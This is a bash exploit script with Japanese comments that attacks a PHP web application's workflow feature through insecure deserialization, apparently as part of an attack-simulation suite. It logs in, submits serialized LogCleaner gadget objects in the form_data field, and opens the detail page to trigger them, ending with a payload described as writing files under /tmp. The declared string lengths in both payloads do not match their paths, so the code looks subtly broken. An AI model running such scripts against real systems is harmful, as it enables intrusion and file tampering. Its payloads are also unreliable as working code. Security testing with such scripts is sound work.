#!/bin/bash
# 安全でないデシリアライゼーション
# ワークフロー申請の form_data に PHP シリアライズ形式のペイロードを送信

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== 安全でないデシリアライゼーション ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# ワークフローテンプレートを取得
log "ワークフローテンプレートを確認..."
TEMPLATES=$(get "/workflow/templates")
TEMPLATE_ID=$(echo "$TEMPLATES" | grep -oP '/workflow/applications/create/\K\d+' | head -1)
if [ -z "$TEMPLATE_ID" ]; then
    warn "テンプレートが見つからない。テンプレートを作成..."
    CSRF=$(get_csrf "/workflow/templates/create")
    curl -s -o /dev/null \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/workflow/templates" \
        -d "_token=${CSRF}&name=テスト申請&description=テスト&fields[0][name]=field1&fields[0][type]=text&fields[0][label]=フィールド1"
    TEMPLATES=$(get "/workflow/templates")
    TEMPLATE_ID=$(echo "$TEMPLATES" | grep -oP '/workflow/applications/create/\K\d+' | head -1)
fi
ok "テンプレート ID: $TEMPLATE_ID"
sleep_delay

# 承認者 ID を取得
USERS=$(get "/users")
APPROVER_ID=$(echo "$USERS" | grep -oP '/users/\K\d+' | grep -v "^1$" | head -1)
[ -z "$APPROVER_ID" ] && APPROVER_ID=2
ok "承認者 ID: $APPROVER_ID"
sleep_delay

# Step1: 通常の申請（正常ケース）
log "Step1: 通常のワークフロー申請..."
CSRF=$(get_csrf "/workflow/applications/create/$TEMPLATE_ID")
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/workflow/applications" \
    -d "_token=${CSRF}&template_id=${TEMPLATE_ID}&approver_id=${APPROVER_ID}&action=draft&form_data[field1]=normal+value")
ok "通常申請: HTTP $STATUS"
sleep_delay

# Step2: PHP シリアライズ形式のペイロード（LogCleaner ガジェット）
log "Step2: LogCleaner ガジェットを含む PHP serialize ペイロードを送信..."
# O:22:"App\Support\LogCleaner":2:{s:7:"logPath";s:15:"/tmp/pwned.txt";s:6:"action";s:6:"rotate";}
# 注: これをフォームデータとして form_data フィールドに直接文字列で送信
PAYLOAD='O:22:"App\Support\LogCleaner":2:{s:7:"logPath";s:15:"/tmp/pwned.txt";s:6:"action";s:6:"rotate";}'

CSRF=$(get_csrf "/workflow/applications/create/$TEMPLATE_ID")
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/workflow/applications" \
    -d "_token=${CSRF}&template_id=${TEMPLATE_ID}&approver_id=${APPROVER_ID}&action=draft" \
    --data-urlencode "form_data=$PAYLOAD")
ok "デシリアライゼーションペイロード送信: HTTP $STATUS"
sleep_delay

# Step3: 申請詳細ページを閲覧してデシリアライゼーションを発火
log "Step3: 申請詳細ページを閲覧（デシリアライゼーション発火）..."
APPS=$(get "/workflow/applications")
APP_ID=$(echo "$APPS" | grep -oP '/workflow/applications/\K\d+' | tail -1)
if [ -n "$APP_ID" ]; then
    RESP=$(get "/workflow/applications/$APP_ID")
    ok "申請詳細を閲覧: ID=$APP_ID"
fi

# Step4: より危険なペイロード（ファイル書き込み）
log "Step4: ファイル書き込みを行うペイロード..."
PAYLOAD2='O:22:"App\Support\LogCleaner":2:{s:7:"logPath";s:25:"/tmp/attacker_marker.txt";s:6:"action";s:6:"rotate";}'
CSRF=$(get_csrf "/workflow/applications/create/$TEMPLATE_ID")
curl -s -o /dev/null \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/workflow/applications" \
    -d "_token=${CSRF}&template_id=${TEMPLATE_ID}&approver_id=${APPROVER_ID}&action=submit" \
    --data-urlencode "form_data=$PAYLOAD2"
ok "ファイル書き込みペイロード送信完了"

log "デシリアライゼーション攻撃完了"
